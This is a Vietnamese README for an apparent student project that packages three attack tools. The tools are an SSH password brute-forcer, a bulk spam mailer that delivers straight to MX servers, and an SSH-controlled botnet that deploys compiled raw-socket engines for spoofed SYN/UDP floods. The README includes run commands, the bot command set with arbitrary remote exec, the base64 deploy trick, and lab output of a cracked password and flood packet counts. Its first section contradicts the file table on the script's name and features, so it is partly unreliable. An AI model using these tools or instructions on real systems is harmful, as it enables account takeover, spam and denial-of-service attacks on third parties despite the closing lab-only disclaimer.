# SSH Botnet — 3 kịch bản (Nhóm 9)

Cài đặt thực hành cho báo cáo *"Tìm Hiểu Về SSH Botnet"*: ba chương trình Python
hoàn chỉnh, chạy được với target Internet, có đo lường hiệu quả thật.

| File | Kịch bản | Kỹ thuật |
|---|---|---|
| `k1_bruteforce_ssh.py` | Dò mật khẩu SSH | TCP → KEX → `auth_password` thật của paramiko, đa mục tiêu, đa luồng, rate limit, resume, key-auth |
| `k2_spam_smtp.py` | Gửi thư hàng loạt | `smtplib` + `EmailMessage`; 2 chế độ: relay có auth (STARTTLS/SMTPS) và **direct-to-MX** (tự phân tích bản ghi MX rồi giao thẳng cổng 25) |
| `k3_ssh_botnet.py` | BotMaster + bot + DDoS | Master SSH vào từng bot, đẩy agent, bot phát **SYN/UDP flood** bằng engine C biên dịch tại chỗ, ghi status JSON, master tổng hợp pps |

Khác bản trong báo cáo: cả ba đều là chương trình thật, không phải đoạn minh hoạ.
Ví dụ bản báo cáo dùng `itertools` để "đoán" một chuỗi hard-code — không liên quan
gì tới SSH; ở đây mỗi lần thử là một phiên SSH thật và được xác thực bằng `id -un`.

## Cài đặt

```bash
python3 -m pip install -r requirements.txt   # paramiko
```

Tuỳ chọn: `hping3` (engine dự phòng cho k3), `dig` (fallback phân tích MX cho k2),
`cc`/`gcc` trên bot (để build engine C — nhanh nhất).

## 1. `ssh_bruteforce.py`
Script thực hiện tấn công từ điển (Dictionary Attack) cơ bản vào giao thức SSH sử dụng thư viện `paramiko`. Cấu hình mục tiêu và từ điển được khai báo trực tiếp trong mã nguồn (Hardcoded).

```bash
# Chạy kịch bản tấn công (Cấu hình IP, User, Wordlist trong file code trước khi chạy)
python3 ssh_bruteforce.py
```

Điểm chính:
- Cơ chế hoạt động: Đọc danh sách mật khẩu từ file password.txt, thiết lập kết nối TCP tới cổng 22 của IP mục tiêu và gửi yêu cầu xác thực (auth_password). Quá trình lặp lại cho đến khi tìm thấy mật khẩu đúng hoặc hết danh sách.
- Cấu hình linh hoạt: Các biến HOST, USER, WORDLIST được khai báo ở đầu file giúp dễ dàng thay đổi mục tiêu cho các kịch bản Lab khác nhau.
- Cơ chế Delay: Sử dụng time.sleep(1) sau mỗi lần thử sai để tránh gây nghẽn kết nối hoặc bị hệ thống phát hiện (giống hành vi người dùng thật).
- Xử lý lỗi: Phân biệt rõ ràng giữa lỗi xác thực (paramiko.AuthenticationException - sai mật khẩu) và lỗi kết nối mạng (Exception - timeout, từ chối kết nối).
- Kết quả: In trực tiếp trạng thái ra màn hình Terminal. Dừng ngay lập tức và in ra mật khẩu chính xác khi đăng nhập thành công.

Kết quả đo trong lab (Máy Kali tấn công máy Ubuntu, user User, wordlist 9 dòng, mật khẩu đúng ở dòng 9):
[*] Bắt đầu tấn công SSH Brute-force tới 192.168.1.20 (User: User)...

[-] Thất bại: 123456
[-] Thất bại: admin
[-] Thất bại: password
[-] Thất bại: letmein
[-] Thất bại: qwerty
[-] Thất bại: root
[-] Thất bại: 12345678
[-] Thất bại: 111111
[+] THÀNH CÔNG! Username: User | Password: Admin123

[-] Tấn công kết thúc.

## 2. `k2_spam_smtp.py`

Hai chế độ.

**a) `relay`** — đăng nhập SMTP relay có xác thực (Gmail App Password, SES, Mailgun…):

```bash
python3 k2_spam_smtp.py --mode relay --host smtp.gmail.com --port 587 \
    --tls starttls --user me@gmail.com \
    --to-file list.csv --subject "Xin chao {name}" --body-file body.txt \
    --count 2 --workers 8 --rate 5
# mật khẩu: --password, hoặc env SMTP_PASSWORD, hoặc nhập ẩn
```

**b) `direct-mx`** — không cần relay, tự tìm MX của từng domain rồi giao thẳng cổng 25:

```bash
python3 k2_spam_smtp.py --mode direct-mx --from noreply@yourdomain.tld \
    --to-file list.csv --subject "Xin chao {name}" --body "Noi dung {index}" \
    --workers 8 --delay 1

# xem kế hoạch MX + sinh .eml, không gửi thật
python3 k2_spam_smtp.py --mode direct-mx --dry-run --from a@yourdomain.tld \
    --to x@gmail.com --to y@outlook.com --subject Hi --body Hello --save-dir out
```

Điểm chính: `{email} {name} {domain} {index}` trong subject/body; retry có backoff
cho 4xx, 5xx là permanent; cache kết nối theo domain/relay (`--max-per-conn`);
`--header`, `--reply-to`, `--unsubscribe`, `--html`; ghi `.eml` bằng `--dry-run`.

> **Thực tế khi test với Gmail:** `direct-mx` giao được tới `gmail-smtp-in`
> nhưng bị từ chối đúng luật —
> `550 5.7.26 … requires all senders to authenticate with either SPF or DKIM`
> (và `550 5.7.26 … domain's DMARC policy` nếu From là `example.com`).
> Muốn vào inbox Gmail/Outlook **phải dùng `relay` có xác thực** (App Password),
> hoặc domain gửi có SPF + DKIM + DMARC hợp lệ. Công cụ báo đúng mã lỗi và lý do.

Test nội bộ bằng sink SMTP (`tools/smtp_sink.py`, không auth, không TLS):

```bash
python3 tools/smtp_sink.py /tmp/mailbox 2525 &
python3 k2_spam_smtp.py --mode relay --host 127.0.0.1 --port 2525 --tls none \
    --from a@lab.local --to-file rcpts.csv --count 2 --workers 4
# -> sent=40 failed=0, sink nhận đủ 40 file .eml, subject đã cá nhân hoá
```

## 3. `k3_ssh_botnet.py`

```bash
cp bots.example.json bots.json     # sửa host/user/password
python3 k3_ssh_botnet.py --bots bots.json
```

Lệnh trong shell của master:

```
list                                  trang thai ket noi bot
ping [bot...]                         SSH + thong tin may (ip, kernel, cc, hping3)
sysinfo                               CPU/RAM/load
deploy [bot...]                       day agent + engine C, bien dich tai bot
attack <target[,t2,..]> <port> [duration=10] [pps=1000] [source=own|rand|IP] [flood=syn|udp]
status [bot...]                       doc status agent (sent / pps / elapsed)
stop [bot...]                         dung agent + hping3
exec <lenh...>                        chay lenh tren moi bot
```

Chạy không tương tác (dùng cho test tự động):

```bash
python3 k3_ssh_botnet.py --bots bots.json --monitor 5 \
  --run "ping" --run "deploy" \
  --run "attack 203.0.113.10,203.0.113.11 80 15 5000 rand" \
  --run "status" --run "stop"
```

Kiến trúc:

- Mỗi bot = 1 thread + 1 kênh SSH **bền vững** (keepalive 30 s), lệnh xếp hàng qua
  `queue`, tự nối lại khi đứt.
- `deploy` chỉ dùng **một** lệnh shell: `echo <base64> | base64 -d` cho agent Python
  và cho `syn.c`, sau đó `cc -O3` tại bot. Không cần SFTP, không cần apt.
- Agent chạy nền (`nohup`), ghi `/tmp/.k3_agent.status.json` (atomic rename) gồm
  `pid, sent, elapsed, running, engine, pps, flood`. Master đọc file này để tổng hợp.
- **3 engine**, agent tự chọn (`--engine auto`):
  - `c` — raw socket C, header đã tiền tính, pacing theo pps, đếm chính xác số gói.
  - `hping3` — `-S -p <port> -d 0 -i u<interval>` (+ `--rand-source` / `--spoof`);
    dùng `-i` để giới hạn pps thay vì `--flood` (không treo master).
  - `python` — raw socket thuần Python, fallback khi bot không có `cc` và `hping3`.
- Đa mục tiêu: bot thứ *i* nhận target thứ *i* (round-robin).
- `source`: `own` = IP thật của bot, `rand` = random mỗi gói (spoof), hoặc một IP cụ thể.

### Cấu trúc modul của `k3_ssh_botnet.py`

```text
k3_ssh_botnet.py
│
├── 1. MASTER (chạy trên máy operator)
│   │
│   ├── CLI / Entry
│   │   ├── build_parser()              # argparse: --bots, --run, --monitor, --engine, --flood
│   │   ├── load_bots()                 # đọc bots.json → list[Bot]
│   │   └── main()                      # load bots, test SSH, chạy --run hoặc REPL
│   │
│   ├── Master (class điều phối)
│   │   ├── dispatch
│   │   │   ├── _pick()                 # lọc bot theo tên
│   │   │   ├── broadcast()             # gửi cùng lệnh cho nhiều bot
│   │   │   └── broadcast_map()         # gửi mỗi bot 1 lệnh riêng
│   │   │
│   │   ├── commands (REPL)
│   │   │   ├── cmd_list                # trạng thái kết nối
│   │   │   ├── cmd_ping                # SSH + info máy
│   │   │   ├── cmd_sysinfo             # CPU/RAM/load
│   │   │   ├── cmd_exec                # lệnh shell tùy ý
│   │   │   ├── cmd_deploy              # đẩy agent + engine C
│   │   │   ├── cmd_attack              # ra lệnh flood
│   │   │   ├── cmd_status              # đọc status JSON
│   │   │   ├── cmd_stop                # kill agent/hping3
│   │   │   └── cmd_help                # in danh sách lệnh
│   │   │
│   │   ├── helpers
│   │   │   ├── deploy_cmd()            # sinh chuỗi shell deploy (base64 + cc)
│   │   │   ├── _monitor()              # tổng hợp pps mỗi giây
│   │   │   ├── _print()                # in kết quả broadcast
│   │   │   ├── run_command()           # parse 1 dòng REPL → dispatch
│   │   │   └── close()                 # đóng tất cả bot
│   │   │
│   │   └── utils cấp module
│   │       ├── eprint()                # in stderr
│   │       ├── split_output()          # cắt text sau marker
│   │       └── parse_status()          # parse JSON sau @@STATUS@@
│   │
│   └── Bot (class đại diện 1 bot)
│       ├── config: name, host, port, user, password, keyfile, sudo, timeout
│       ├── state: client, q (queue), last_error, thread
│       ├── _connect()                  # tạo SSHClient + keepalive
│       ├── _alive() / _drop()          # kiểm tra / đóng kết nối
│       ├── exec()                      # chạy lệnh SSH, retry 1 lần
│       ├── _loop()                     # thread nền đọc queue
│       ├── submit()                    # đẩy lệnh vào queue → Future
│       ├── close()                     # dừng thread + đóng SSH
│       └── state()                     # trả "up" / "down" / "error"
│
├── 2. AGENT (nhúng trong AGENT_SRC, chạy trên bot)
│   │
│   ├── CLI
│   │   └── main()                      # parse args, validate, signal, chọn engine
│   │
│   ├── Status (class ghi status JSON)
│   │   ├── __init__()                  # data + Lock, ghi ngay
│   │   ├── update()                    # cập nhật field + ghi
│   │   └── write()                     # ghi .tmp rồi os.replace (atomic)
│   │
│   ├── engine selector
│   │   └── pick_engine()               # auto: c → hping3 → python
│   │
│   ├── engine runners
│   │   ├── run_c()                     # gọi binary .k3_syn
│   │   ├── run_hping3()                # hping3 -S -p -d -i u...
│   │   └── run_python()                # raw socket + IP_HDRINCL
│   │
│   ├── packet builder (engine python)
│   │   ├── csum()                      # checksum 16-bit
│   │   ├── rand_src_bytes()            # IP nguồn ngẫu nhiên
│   │   └── build_syn()                 # dựng gói IPv4 + TCP SYN
│   │
│   └── signal
│       └── _stop()                     # SIGTERM/SIGINT → _running = False
│
└── 3. ENGINE C (nhúng trong C_SRC, biên dịch bằng cc -O3 trên bot)
    │
    ├── main()                          # parse argv, raw socket, vòng lặp gửi
    ├── on_sig()                        # signal handler, g_run = 0
    ├── xr()                            # xorshift32 PRNG
    ├── now_s()                         # clock_gettime MONOTONIC
    ├── sum16() / fold()                # checksum IP/TCP
    ├── rand_src()                      # sinh IP nguồn ngẫu nhiên
    └── write_status()                  # ghi JSON atomic (.tmp + rename)
```

Tóm gọn luồng giữa 3 khối:

```text
Master ──SSH──▶ Bot ──deploy──▶ AGENT (Python) ──chọn──▶ Engine C / hping3 / python
   ▲                                                        │
   └──────────── đọc status JSON ◀── ghi status ◀───────────┘
```

| Khối | Chạy ở đâu | Nhiệm vụ |
|---|---|---|
| **Master** | Máy operator | Điều phối, gửi lệnh, tổng hợp |
| **Bot** | Trong Master | 1 SSH + 1 thread, đại diện 1 máy đích |
| **Agent** | Trên bot | Chọn engine, gửi gói, ghi status |
| **Engine C** | Trên bot | Gửi gói tốc độ cao (raw socket) |

### Lab bằng Docker (thay VirtualBox)

`tools/docker_lab.sh` dựng 3 "bot" + 1 "victim", mỗi container một IP riêng —
tương đương 4 VM nhưng nhẹ hơn nhiều:

```bash
./tools/docker_lab.sh up      # ubuntu:24.04 + openssh-server + gcc + hping3 + tcpdump
python3 k3_ssh_botnet.py --bots bots.json      # bots.json = bots.example.json
./tools/docker_lab.sh down
```

Với VirtualBox: đặt 3 VM ở chế độ NAT Network (`192.168.56.101-103`), cài
`openssh-server` + `gcc`, rồi sửa `bots.json` tương ứng — định dạng file giống hệt.

### Kết quả đo thật trong lab

Test 1 — 3 bot, C engine, 5 000 pps/bot, 5 s, `--source rand`, victim bắt bằng tcpdump:

```
[*] Attack 172.30.0.100:80 flood=syn duration=5s pps/bot=5000 engine=c tren 3 bot
    pps=    15612 | tong sent=30750 | bot chay=3
    pps=    15443 | tong sent=46500 | bot chay=3
    pps=    15536 | tong sent=62250 | bot chay=3
  [bot1] sent=25000   [bot2] sent=25000   [bot3] sent=25000

victim tcpdump: 75000 goi SYN   (dung bang 3 x 25000, khong mat goi)
```

Test 2 — vòng đời start → status → stop (3 000 pps/bot, duration 60 s, dừng sau ~1,4 s):

```
status: bot1..3  RUN=True  ENGINE=c  SENT=3000  ELAPSED=1.0
stop  : [bot1] STOPPED [bot2] STOPPED [bot3] STOPPED
status: bot1..3  RUN=False ENGINE=c  SENT=4350  ELAPSED=1.41
```

Test 3 — engine dự phòng: `--engine python` 800 pps/bot chạy đúng 800 pps;
`--engine hping3 --flood udp` cổng 53 chạy đúng, victim bắt được gói UDP.

### Ghi chú vận hành

- Nếu bot là Ubuntu 22.04 trong Docker mà sshd log `ppoll: Invalid argument` liên
  tục (sshd 8.9 trên kernel WSL2) → dùng base image Ubuntu 24.04 (sshd 9.6) như
  `tools/docker_lab.sh`.
- `stop` dùng `pkill -f '[k]3_agent[.]py'` (bracket) để không tự kill shell đang chạy lệnh.
- Agent giới hạn `duration ≤ 86400`, `pps ≤ 1 000 000`, và từ chối target không
  phân giải được — tránh flood nhầm do lỗi gõ.

## Cấu trúc

```
k1_bruteforce_ssh.py     dò mật khẩu SSH đa mục tiêu
k2_spam_smtp.py          gửi thư: relay có auth / direct-to-MX
k3_ssh_botnet.py         BotMaster + agent SYN/UDP flood (3 engine)
words.txt                wordlist mẫu (102 mật khẩu phổ biến)
bots.example.json        mẫu cấu hình bot (Docker 172.30.0.x / VBox 192.168.56.x)
requirements.txt         paramiko
tools/smtp_sink.py       SMTP sink để test k2 (không auth, lưu .eml)
tools/docker_lab.sh      dựng/xoá lab 3 bot + 1 victim
```

## Miễn trừ

Chỉ dùng cho môi trường lab được phép: máy của bạn, VM/container của bạn, hoặc
target nằm trong scope uỷ quyền bằng văn bản. Brute-force SSH, gửi thư hàng loạt
và flood đều là hành vi bị pháp luật xử lý khi nhắm vào hệ thống không được phép.
`k2 --mode direct-mx` gửi thư không qua relay xác thực sẽ bị Gmail/Outlook chặn
(SPF/DKIM) và làm hỏng uy tín IP/domain của bạn.
